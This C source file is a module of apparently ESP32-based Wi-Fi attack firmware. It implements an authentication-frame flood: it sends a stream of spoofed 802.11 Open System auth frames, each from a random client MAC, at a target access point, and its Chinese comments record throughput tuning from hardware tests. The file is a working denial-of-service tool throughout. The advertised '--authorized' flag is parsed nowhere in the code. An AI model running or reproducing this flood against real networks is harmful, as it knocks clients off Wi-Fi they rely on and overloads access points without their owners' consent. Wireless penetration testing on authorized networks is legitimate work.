#include "mod_authflood.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "chimera_mac.h"
#include "chimera_radio.h"
#include "chimera_settings.h"
#include "radio_core.h"
#include "sysmon.h"

#define AUTHFLOOD_TASK_STACK 3072
#define AUTHFLOOD_TASK_PRIO  5

static const char *TAG = "authflood";

static portMUX_TYPE s_lock = portMUX_INITIALIZER_UNLOCKED;
static mod_authflood_status_t s_st;
static volatile bool s_cancel = false;
static volatile bool s_busy = false;
static TaskHandle_t s_task = NULL;
static uint8_t s_bssid[6];
static uint8_t s_channel = 1;
static uint8_t s_band = 0;
static uint16_t s_secs = 30;
static bool s_configured = false;

void mod_authflood_get_status(mod_authflood_status_t *out)
{
    portENTER_CRITICAL(&s_lock);
    *out = s_st;
    portEXIT_CRITICAL(&s_lock);
}

void mod_authflood_configure(const uint8_t bssid[6], uint8_t channel, uint8_t band, uint16_t secs)
{
    memcpy(s_bssid, bssid, 6);
    s_channel = channel;
    s_band = band ? 1 : 0;
    s_secs = secs;
    s_configured = true;
    portENTER_CRITICAL(&s_lock);
    memcpy(s_st.bssid, bssid, 6);
    s_st.channel = channel;
    s_st.band = s_band;
    s_st.secs = secs;
    portEXIT_CRITICAL(&s_lock);
}

static void build_auth(uint8_t f[30], const uint8_t bssid[6], const uint8_t sa[6])
{
    memset(f, 0, 30);
    f[0] = 0xB0; /* management: authentication */
    f[1] = 0x00;
    memcpy(&f[4], bssid, 6);  /* addr1 DA = AP */
    memcpy(&f[10], sa, 6);    /* addr2 SA = 随机客户端 MAC */
    memcpy(&f[16], bssid, 6); /* addr3 BSSID */
    /* body: auth algorithm 0 (Open System), transaction seq 1, status 0 */
    f[24] = 0x00; f[25] = 0x00;
    f[26] = 0x01; f[27] = 0x00;
    f[28] = 0x00; f[29] = 0x00;
}

/* 按绝对截止时间休眠：不把每轮发送耗时累积成节拍漂移（1000Hz tick，1ms 粒度） */
static void delay_until_us(int64_t deadline_us)
{
    int64_t remain = deadline_us - esp_timer_get_time();
    if (remain <= 0) {
        return;
    }
    uint32_t ms = (uint32_t)((remain + 999) / 1000);
    vTaskDelay(pdMS_TO_TICKS(ms));
}

static void stats_flush(uint32_t *ok, uint32_t *fail, int8_t *last_err)
{
    portENTER_CRITICAL(&s_lock);
    s_st.sent += *ok;
    s_st.failed += *fail;
    if (*last_err != 0) {
        s_st.last_err = *last_err;
    }
    *ok = 0;
    *fail = 0;
    *last_err = 0;
    portEXIT_CRITICAL(&s_lock);
}

static void stats_print(void)
{
    uint32_t sent_total, failed_total;
    portENTER_CRITICAL(&s_lock);
    sent_total = s_st.sent;
    failed_total = s_st.failed;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:authflood.stat:{\"sent\":%lu,\"failed\":%lu}\n",
           (unsigned long)sent_total, (unsigned long)failed_total);
}

static void authflood_task(void *arg)
{
    (void)arg;

    bool band_ok = false;
    esp_err_t err = radio_core_set_band((radio_band_t)s_band);
    if (err == ESP_OK) {
        err = radio_core_set_channel(s_channel);
        band_ok = (err == ESP_OK);
    }
    if (!band_ok) {
        ESP_LOGE(TAG, "set band/channel failed: %s", esp_err_to_name(err));
    }

    chimera_settings_t sc;
    chimera_settings_load(&sc);
    /*
     * v0.14.0 实机 sweep（ESP32-C5，2s Authflood）：
     *   burst 1/2/4/8/16 @20ms → sent 70/67/66/69/70，failed 15/50/55/62/65
     *   burst 1 @50ms → sent 40, failed 0（无冷却，2s 整）
     * 成功帧数上限与 burst 无关（驱动 TX 资源限制约 35/s，2s 约 70 帧），但大 burst 只会
     * 把更多帧撞在 NO_MEM 上。Authflood 固定每轮 1 帧，间隔仍取 deauth_interval_ms。
     */
    int burst = 1;
    uint16_t interval = (sc.deauth_interval_ms >= 10) ? sc.deauth_interval_ms : 20;

    uint8_t frame[30];
    uint8_t sa[6];
    const int64_t interval_us = (int64_t)interval * 1000LL;
    int64_t start_us = esp_timer_get_time();
    int64_t end_us = s_secs ? (start_us + (int64_t)s_secs * 1000000LL) : 0;
    int64_t next_stat_us = start_us + 1000000LL;
    int64_t next_tx_us = start_us;
    uint32_t ok = 0, fail = 0;
    int8_t last_err = 0;
    bool logged_err = false;
    bool any_ok = false;
    int zero_rounds = 0;
    esp_err_t fatal_err = ESP_OK;
    uint32_t nomem_backoff_ms = 0;
    bool had_nomem = false;
    bool thermal_stop = false;

    while (!s_cancel && band_ok && (end_us == 0 || esp_timer_get_time() < end_us)) {
        sysmon_thermal_action_t th = sysmon_thermal_guard(NULL);
        if (th == SYSMON_THERMAL_STOP) {
            thermal_stop = true;
            break;
        }
        int round_ok = 0;
        bool round_nomem = false;
        for (int i = 0; i < burst; i++) {
            /* 每帧新的随机客户端 MAC（本地管理位 = 1，单播位 = 0）。
             * v0.11.2 实机已验证：复用 1..64 个 SA 的池子对 NO_MEM 没有帮助，
             * 限制与 SA 数量无关，因此恢复每帧独立随机 MAC。 */
            esp_fill_random(sa, 6);
            sa[0] = (uint8_t)((sa[0] & 0xfe) | 0x02);
            build_auth(frame, s_bssid, sa);
            /*
             * v0.12.1 实机对比：WIFI_IF_STA + 手动序号(en_sys_seq=false) 与 v0.12.0 的
             * WIFI_IF_AP + en_sys_seq=true 吞吐接近（2s 69-76 vs 70），且两者在 NO_MEM 后
             * 3 秒内都会让紧随其后的 Deauth 继承 ESP_ERR_NO_MEM（21/179，等 3s 后恢复 200/0）。
             * STA 变体没有明确收益，故恢复 AP 接口 + 系统序号，并在退出前加冷却（见下）。
             */
            err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), true);
            if (err == ESP_OK) {
                ok++;
                round_ok++;
                any_ok = true;
            } else {
                fail++;
                last_err = (int8_t)err;
                if (!logged_err) {
                    ESP_LOGW(TAG, "80211_tx failed: %s", esp_err_to_name(err));
                    logged_err = true;
                }
                if (err == ESP_ERR_NO_MEM) {
                    /*
                     * 实机 v0.11.1：打过补丁后 Auth 帧可发，但每 20ms 一组 4 帧的
                     * 全速洪泛在 ~47 帧后进入 NO_MEM，此后约 85% 的尝试都白失败。
                     * NO_MEM 时本轮立即停手（不把剩余帧撞完），整轮 0 成功时按
                     * 20→40→80→160→200ms 指数退避，有成功即清零；给驱动释放资源留时间，
                     * 同时避免把 CPU/驱动接口耗在无意义的失败重试上。
                     */
                    round_nomem = true;
                    had_nomem = true;
                    break;
                }
            }
        }
        if (round_nomem) {
            if (round_ok > 0) {
                nomem_backoff_ms = 0;
            } else if (nomem_backoff_ms == 0) {
                nomem_backoff_ms = interval;
            } else if (nomem_backoff_ms < 200) {
                nomem_backoff_ms *= 2;
                if (nomem_backoff_ms > 200) {
                    nomem_backoff_ms = 200;
                }
            }
        } else if (round_ok > 0) {
            nomem_backoff_ms = 0;
        }
        /*
         * 快速失败：ESP32-C5 官方 libnet80211 不接受 Open System Auth 子类型 0xB0，
         * 每帧返回 ESP_ERR_INVALID_ARG 并在驱动里打印 "unsupport frame type: 0b0"。
         * 从未成功过且整轮失败时中止，避免整个时长内持续刷日志。其他错误连续两轮才判死。
         */
        if (round_ok == 0 && !any_ok) {
            if (err == ESP_ERR_INVALID_ARG || ++zero_rounds >= 2) {
                fatal_err = err;
                break;
            }
        } else {
            zero_rounds = 0;
        }
        int64_t now = esp_timer_get_time();
        if (now >= next_stat_us) {
            stats_flush(&ok, &fail, &last_err);
            next_stat_us = now + 1000000LL;
            stats_print();
        }
        now = esp_timer_get_time();
        int64_t step_us = interval_us + (int64_t)nomem_backoff_ms * 1000LL;
        if (th == SYSMON_THERMAL_THROTTLE) {
            step_us *= 4;
        }
        next_tx_us += step_us;
        if (next_tx_us <= now) {
            next_tx_us = now + step_us;
        }
        if (end_us != 0 && next_tx_us >= end_us) {
            break;
        }
        delay_until_us(next_tx_us);
    }

    stats_flush(&ok, &fail, &last_err);
    if (fatal_err != ESP_OK) {
        ESP_LOGE(TAG, "raw Auth TX rejected by driver (%s) - aborting instead of retry storm",
                 esp_err_to_name(fatal_err));
        printf("EVT:authflood.unsupported:{\"err\":\"%s\"}\n", esp_err_to_name(fatal_err));
    }
    stats_print();
    if (thermal_stop) {
        printf("EVT:authflood.thermal:{\"state\":\"stopped\"}\n");
    }

    /*
     * NO_MEM 冷却（实机 v0.12.0/v0.12.1 发现）：Authflood 在 NO_MEM 结束后立刻跑
     * Deauth（仍是同一套驱动 TX 资源）会得到 sent=21, failed=179（ESP_ERR_NO_MEM）；
     * 空闲 3 秒后 Deauth 恢复 200/0。因此在还持有射频锁时等最多 3 秒让驱动回收资源，
     * 再恢复 AP/释放锁，避免下一个工具“莫名失败”。stop 可提前打断等待。
     */
    if (had_nomem) {
        portENTER_CRITICAL(&s_lock);
        s_st.cooling = true;
        portEXIT_CRITICAL(&s_lock);
        printf("EVT:authflood.cooling:{\"state\":\"start\",\"ms\":3000}\n");
        for (int i = 0; i < 30 && !s_cancel; i++) {
            vTaskDelay(pdMS_TO_TICKS(100));
        }
        portENTER_CRITICAL(&s_lock);
        s_st.cooling = false;
        portEXIT_CRITICAL(&s_lock);
        printf("EVT:authflood.cooling:{\"state\":\"done\"}\n");
    }

    (void)radio_core_restore_default_ap();

    bool cancelled = s_cancel || thermal_stop;
    /* 先清本任务的退出状态，再释放 busy；旧任务不再在释放 busy 后写共享变量（防 stop/start 竞争） */
    portENTER_CRITICAL(&s_lock);
    s_st.running = false;
    s_st.done = true;
    s_cancel = false;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:task.state:{\"tool\":\"wifi.authflood\",\"state\":\"%s\"}\n",
           cancelled ? "cancelled" : "done");
    chimera_radio_release("wifi.authflood");
    portENTER_CRITICAL(&s_lock);
    s_busy = false;
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
}

static esp_err_t authflood_run(int argc, char **argv)
{
    /* CLI：run wifi.authflood <bssid> <ch> <2.4g|5g> [secs] [--authorized] */
    if (argc >= 3) {
        uint8_t bssid[6];
        if (!chimera_mac_parse(argv[0], bssid)) {
            printf("usage: run wifi.authflood <bssid> <ch> <2.4g|5g> [secs] [--authorized]\n");
            return ESP_ERR_INVALID_ARG;
        }
        long ch = strtol(argv[1], NULL, 10);
        uint8_t band = 0;
        if (strcmp(argv[2], "5g") == 0 || strcmp(argv[2], "5") == 0) {
            band = 1;
        } else if (strcmp(argv[2], "2.4g") == 0 || strcmp(argv[2], "2g") == 0 || strcmp(argv[2], "2.4") == 0) {
            band = 0;
        } else {
            printf("err: band must be 2.4g or 5g\n");
            return ESP_ERR_INVALID_ARG;
        }
        /* 先用 long 范围挡住 256+ 的回绕（如 292 → 36 会被误当成合法 5G 信道） */
        if (ch < 1 || ch > 177 || !radio_core_channel_valid((radio_band_t)band, (uint8_t)ch)) {
            printf("err: invalid channel %ld for band %s\n", ch, argv[2]);
            return ESP_ERR_INVALID_ARG;
        }
        uint16_t secs = 30;
        for (int i = 3; i < argc; i++) {
            if (argv[i][0] >= '0' && argv[i][0] <= '9') {
                long s = strtol(argv[i], NULL, 10);
                if (s < 0 || s > 3600) {
                    printf("err: secs 0-3600\n");
                    return ESP_ERR_INVALID_ARG;
                }
                secs = (uint16_t)s;
            }
        }
        mod_authflood_configure(bssid, (uint8_t)ch, band, secs);
    } else if (!s_configured) {
        printf("usage: run wifi.authflood <bssid> <ch> <2.4g|5g> [secs] [--authorized]\n");
        return ESP_ERR_INVALID_ARG;
    }

    if (s_busy) {
        return ESP_ERR_INVALID_STATE;
    }
    if (!radio_core_is_ready()) {
        esp_err_t e = radio_core_init();
        if (e != ESP_OK) {
            return e;
        }
    }
    if (!chimera_radio_claim("wifi.authflood")) {
        return ESP_ERR_INVALID_STATE;
    }

    portENTER_CRITICAL(&s_lock);
    if (s_busy) {
        portEXIT_CRITICAL(&s_lock);
        return ESP_ERR_INVALID_STATE;
    }
    s_busy = true;
    s_cancel = false;
    s_st.running = true;
    s_st.done = false;
    s_st.cooling = false;
    s_st.sent = 0;
    s_st.failed = 0;
    s_st.last_err = 0;
    portEXIT_CRITICAL(&s_lock);

    if (xTaskCreate(authflood_task, "authflood", AUTHFLOOD_TASK_STACK, NULL, AUTHFLOOD_TASK_PRIO, &s_task) != pdPASS) {
        portENTER_CRITICAL(&s_lock);
        s_busy = false;
        s_st.running = false;
        portEXIT_CRITICAL(&s_lock);
        chimera_radio_release("wifi.authflood");
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t mod_authflood_stop(void)
{
    if (!s_busy) {
        return ESP_OK;
    }
    s_cancel = true;
    return ESP_OK;
}

static esp_err_t authflood_status(char *out, size_t out_len)
{
    const char *state = s_busy ? (s_cancel ? "stopping" : "running") : (s_st.done ? "done" : "idle");
    snprintf(out, out_len, "%s", state);
    return ESP_OK;
}

const chimera_tool_t chimera_tool_wifi_authflood = {
    .name = "wifi.authflood",
    .summary = "Authentication 帧泛洪（随机客户端 MAC 连发 Open 认证，仅授权网络）",
    .category = CHIMERA_CAT_WIFI,
    .caps = CHIMERA_CAP_WIFI_2G | CHIMERA_CAP_WIFI_5G | CHIMERA_CAP_ACTIVE,
    .init = NULL,
    .run = authflood_run,
    .stop = mod_authflood_stop,
    .status = authflood_status,
    .deinit = NULL,
};
